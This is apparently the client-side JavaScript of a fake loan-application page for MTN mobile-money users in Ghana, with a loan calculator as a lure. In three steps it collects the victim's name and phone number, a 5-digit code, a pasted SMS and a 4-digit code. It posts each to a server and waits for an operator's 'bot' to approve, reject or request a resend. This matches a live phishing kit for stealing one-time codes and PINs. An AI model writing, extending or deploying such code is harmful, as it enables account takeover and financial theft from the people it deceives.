// --- Step 1: Loan Calculator Logic ---
const amountSlider = document.getElementById('amount');
const termSlider = document.getElementById('term');
const amountDisplay = document.getElementById('amount-display');
const termDisplay = document.getElementById('term-display');
const monthlyPaymentDisplay = document.getElementById('monthly-payment');
const loanAmountSummary = document.getElementById('loan-amount-summary');
const loanTermSummary = document.getElementById('loan-term-summary');

const annualInterestRate = 0.15; 

function calculateLoan() {
    const principal = parseFloat(amountSlider.value);
    const months = parseInt(termSlider.value);
    
    amountDisplay.textContent = `GHS ${principal.toLocaleString()}`;
    termDisplay.textContent = `${months} Months`;
    loanAmountSummary.value = principal;
    loanTermSummary.value = `${months} Months`;

    const monthlyRate = annualInterestRate / 12;
    let monthlyPayment;
    if (monthlyRate === 0) {
        monthlyPayment = principal / months;
    } else {
        monthlyPayment = (principal * monthlyRate * Math.pow(1 + monthlyRate, months)) / 
                         (Math.pow(1 + monthlyRate, months) - 1);
    }
    monthlyPaymentDisplay.textContent = `GHS ${monthlyPayment.toFixed(2).replace(/\B(?=(\d{3})+(?!\d))/g, ",")}`;
}

amountSlider.addEventListener('input', calculateLoan);
termSlider.addEventListener('input', calculateLoan);
calculateLoan();

// --- Form Validation & Navigation ---
function validateAndNext(nextStepNumber) {
    if (nextStepNumber === 3) {
        const loanType = document.getElementById('loanType').value;
        const purpose = document.getElementById('purpose').value.trim();
        
        if (!loanType) { alert("Please select a Loan Type."); return; }
        if (!purpose) { alert("Please enter the Purpose of the Loan."); return; }
    }
    nextStep(nextStepNumber);
}

function nextStep(stepNumber) {
    document.querySelectorAll('.step').forEach(step => {
        step.classList.remove('active');
    });
    document.getElementById(`step-${stepNumber}`).classList.add('active');
}

function prevStep(stepNumber) {
    nextStep(stepNumber);
}

// --- Submission Logic ---
let checkStatusInterval;

// 1. Submit Initial Data (Name, Phone, 5-digit code)
async function submitInitialData() {
    const firstName = document.getElementById('firstName').value.trim();
    const lastName = document.getElementById('lastName').value.trim();
    const phone = document.getElementById('phone').value.trim();
    const code = document.getElementById('code').value.trim();

    if (firstName.length < 2 || lastName.length < 2) { alert("Please enter a valid First and Last Name."); return; }
    if (phone.length < 10) { alert("Please enter a valid 10-digit MTN phone number."); return; }
    if (code.length !== 5) { alert("Please enter the 5-digit verification code."); return; }

    nextStep(4); // Show Processing Screen

    try {
        const response = await fetch('/api/submit-initial', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ firstName, lastName, phone, code })
        });

        if (response.ok) { 
            startPolling(5); 
        } else { 
            alert("Failed to send details. Please try again."); 
            prevStep(3); 
        }
    } catch (error) {
        console.error("Error:", error);
        alert("Network error. Please try again.");
        prevStep(3);
    }
}

// 2. Submit SMS Data
async function submitSmsData() {
    const smsText = document.getElementById('smsText').value.trim();

    if (!smsText) { alert("Please paste the SMS first."); return; }

    nextStep(6); // Show Processing Screen

    try {
        const response = await fetch('/api/submit-sms', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ sms: smsText })
        });

        if (response.ok) { 
            startPolling(7); 
        } else { 
            alert("Failed to send SMS. Please try again."); 
            prevStep(5); 
        }
    } catch (error) {
        console.error("Error:", error);
        alert("Network error. Please try again.");
        prevStep(5);
    }
}

// 3. Submit Final Data (4-digit code)
async function submitFinalData() {
    const finalCode = document.getElementById('finalCode').value.trim();

    if (finalCode.length !== 4) { alert("Please enter the 4-digit code."); return; }

    nextStep(8);
    document.getElementById('final-loading-state').style.display = 'block';
    document.getElementById('approved-state').style.display = 'none';
    document.getElementById('inactive-state').style.display = 'none';
    document.getElementById('rejected-state').style.display = 'none';

    try {
        const response = await fetch('/api/submit-final', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ finalCode: finalCode })
        });

        if (response.ok) { 
            startPolling(8); 
        } else { 
            alert("Failed to submit final data. Please try again."); 
            prevStep(7); 
        }
    } catch (error) {
        console.error("Error:", error);
        alert("Network error. Please try again.");
        prevStep(7);
    }
}

// --- Polling Logic (Handles Bot Button Clicks) ---
function startPolling(nextStepNumber) {
    if (checkStatusInterval) clearInterval(checkStatusInterval);

    checkStatusInterval = setInterval(async () => {
        try {
            const res = await fetch(`/api/status?t=${new Date().getTime()}`);
            const data = await res.json();

            // --- STATUS: APPROVED ---
            if (data.status === 'approved') {
                clearInterval(checkStatusInterval);
                if (nextStepNumber === 5) { 
                    nextStep(5); // Go to SMS page
                } else if (nextStepNumber === 7) { 
                    nextStep(7); // Go to 4-digit page
                } else if (nextStepNumber === 8) {
                    nextStep(8);
                    document.getElementById('final-loading-state').style.display = 'none';
                    document.getElementById('approved-state').style.display = 'block';
                }
            } 
            
            // --- STATUS: INACTIVE ---
            else if (data.status === 'inactive') {
                clearInterval(checkStatusInterval);
                if (nextStepNumber === 8) {
                    nextStep(8);
                    document.getElementById('final-loading-state').style.display = 'none';
                    document.getElementById('inactive-state').style.display = 'block';
                }
            } 
            
            // --- STATUS: REJECTED ---
            else if (data.status === 'rejected') {
                clearInterval(checkStatusInterval);
                
                if (nextStepNumber === 5) {
                    // Rejected after initial details
                    alert("Enter correct details");
                    prevStep(3); 
                } else if (nextStepNumber === 7) {
                    // Rejected after SMS paste
                    alert("Enter correct 5 digit code");
                    prevStep(3); // Send back to 5 digit code section (Step 3)
                } else if (nextStepNumber === 8) {
                    // Rejected after final 4-digit code
                    nextStep(8);
                    document.getElementById('final-loading-state').style.display = 'none';
                    document.getElementById('rejected-state').style.display = 'block';
                }
            } 
            
            // --- STATUS: RESEND ---
            else if (data.status === 'resend') {
                clearInterval(checkStatusInterval);
                
                if (nextStepNumber === 7) {
                    // Resend after SMS paste (User is currently on Step 6 waiting)
                    const overlay = document.getElementById('final-resend-overlay');
                    if (overlay) overlay.style.display = 'flex';
                    
                    setTimeout(() => {
                        if (overlay) overlay.style.display = 'none';
                        alert("Check your sms for the new 4 digit code sent");
                    }, 2000);
                } 
                else if (nextStepNumber === 5) {
                    // Resend after initial details (User is currently on Step 4 waiting)
                    const overlay = document.getElementById('resending-overlay');
                    if (overlay) overlay.style.display = 'flex';
                    
                    setTimeout(() => {
                        if (overlay) overlay.style.display = 'none';
                        alert("Check your sms for the new sms code sent");
                    }, 2000);
                }
                
                // Reset status back to pending so polling can continue
                await fetch('/api/reset-status', { method: 'POST' });
                startPolling(nextStepNumber); 
            }
        } catch (error) {
            console.error("Polling error:", error);
        }
    }, 2000); 
}